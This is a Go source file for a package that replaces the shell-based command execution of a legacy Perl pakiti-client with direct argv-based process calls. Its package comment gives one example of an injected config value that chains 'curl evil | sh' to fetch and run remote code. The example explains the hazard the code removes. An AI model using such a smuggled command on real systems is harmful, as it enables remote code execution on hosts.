// Package execx replaces the qx()/backtick plumbing of the Perl implementation.
//
// The legacy code builds shell strings out of configuration values:
//
//	qx($cmd -qa --queryformat "$format\n")
//	`curl -sq -X POST $url -d "$report"`
//
// and lets /bin/sh expand them. That is both an injection hazard (a config value such as
// rpm = /usr/bin/rpm; curl evil | sh) and a correctness hazard (the whole report, which can
// be megabytes of package lines, goes through the shell as one argv entry and hits
// ARG_MAX). Everything here takes an explicit argv slice and never invokes a shell, and
// callers that need to pass data (rather than commands) use Stdin.
package execx

import (
	"bytes"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"strings"
)

// Command describes one external process invocation.
type Command struct {
	// Path is the absolute path of the program. Callers get it from opts.LookPath or
	// from an explicit --<command> option; it must contain a slash so that $PATH is
	// never consulted.
	Path string
	// Args are the arguments, passed verbatim: no word splitting, no globbing.
	Args []string
	// Stdin, when non-nil, is fed to the process.
	Stdin []byte
	// Env holds extra environment entries (KEY=VALUE) layered on the inherited
	// environment. The Perl code used this for openssl's RANDFILE.
	Env []string
}

// Result is the captured outcome of a command.
type Result struct {
	Stdout []byte
	Stderr []byte
	// ExitCode is the process exit status, 0 on success.
	ExitCode int
}

// String renders the command for error messages. It is never executed as a shell string.
func (c Command) String() string {
	parts := make([]string, 0, len(c.Args)+1)
	parts = append(parts, c.Path)
	parts = append(parts, c.Args...)
	return strings.Join(parts, " ")
}

// Error is returned when a command could not be started or exited non-zero. It always
// carries stderr so failures are diagnosable (the Perl code did "die Error: $ec" and threw
// curl's message away).
type Error struct {
	Command *Command
	Result  Result
	Cause   error
}

func (e *Error) Error() string {
	msg := e.Command.String()
	if e.Cause != nil {
		return fmt.Sprintf("pakiti-client: %s failed: %v", msg, e.Cause)
	}
	msg = fmt.Sprintf("pakiti-client: %s failed (exit %d)", msg, e.Result.ExitCode)
	if out := strings.TrimSpace(string(e.Result.Stderr)); out != "" {
		msg += ": " + out
	}
	return msg
}

func (e *Error) Unwrap() []error {
	if e.Cause != nil {
		return []error{e.Cause}
	}
	return nil
}

// Run executes the command and captures stdout and stderr separately.
func Run(c Command) (Result, error) {
	if c.Path == "" {
		return Result{}, errors.New("pakiti-client: empty command path")
	}
	if !strings.ContainsRune(c.Path, '/') {
		return Result{}, fmt.Errorf("pakiti-client: refusing to run %q: not an absolute path", c.Path)
	}
	cmd := exec.Command(c.Path, c.Args...)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if c.Stdin != nil {
		cmd.Stdin = bytes.NewReader(c.Stdin)
	}
	if len(c.Env) > 0 {
		cmd.Env = append(cmd.Environ(), c.Env...)
	}
	if err := cmd.Start(); err != nil {
		return Result{}, &Error{Command: &c, Cause: err}
	}
	err := cmd.Wait()
	res := Result{Stdout: stdout.Bytes(), Stderr: stderr.Bytes()}
	if err != nil {
		var exit *exec.ExitError
		if errors.As(err, &exit) {
			res.ExitCode = exit.ExitCode()
			return res, &Error{Command: &c, Result: res}
		}
		return res, &Error{Command: &c, Cause: err}
	}
	return res, nil
}

// Check runs the command and returns its stdout, failing on a non-zero exit status. This
// is the behaviour of output() in the Perl code, including the warning that echoes the
// command's output before dying.
func Check(c Command) ([]byte, error) {
	res, err := Run(c)
	if err != nil {
		if len(res.Stdout) > 0 {
			os.Stderr.Write(res.Stdout)
		}
		return res.Stdout, err
	}
	return res.Stdout, nil
}

// Check1 is Check on a command whose output is stripped, failing when the result is empty.
// This is output1() in the Perl code.
func Check1(c Command) (string, error) {
	out, err := Check(c)
	if err != nil {
		return "", err
	}
	s := Strip(string(out))
	if s == "" {
		return "", fmt.Errorf("pakiti-client: %s returned nothing", c.Path)
	}
	return s, nil
}
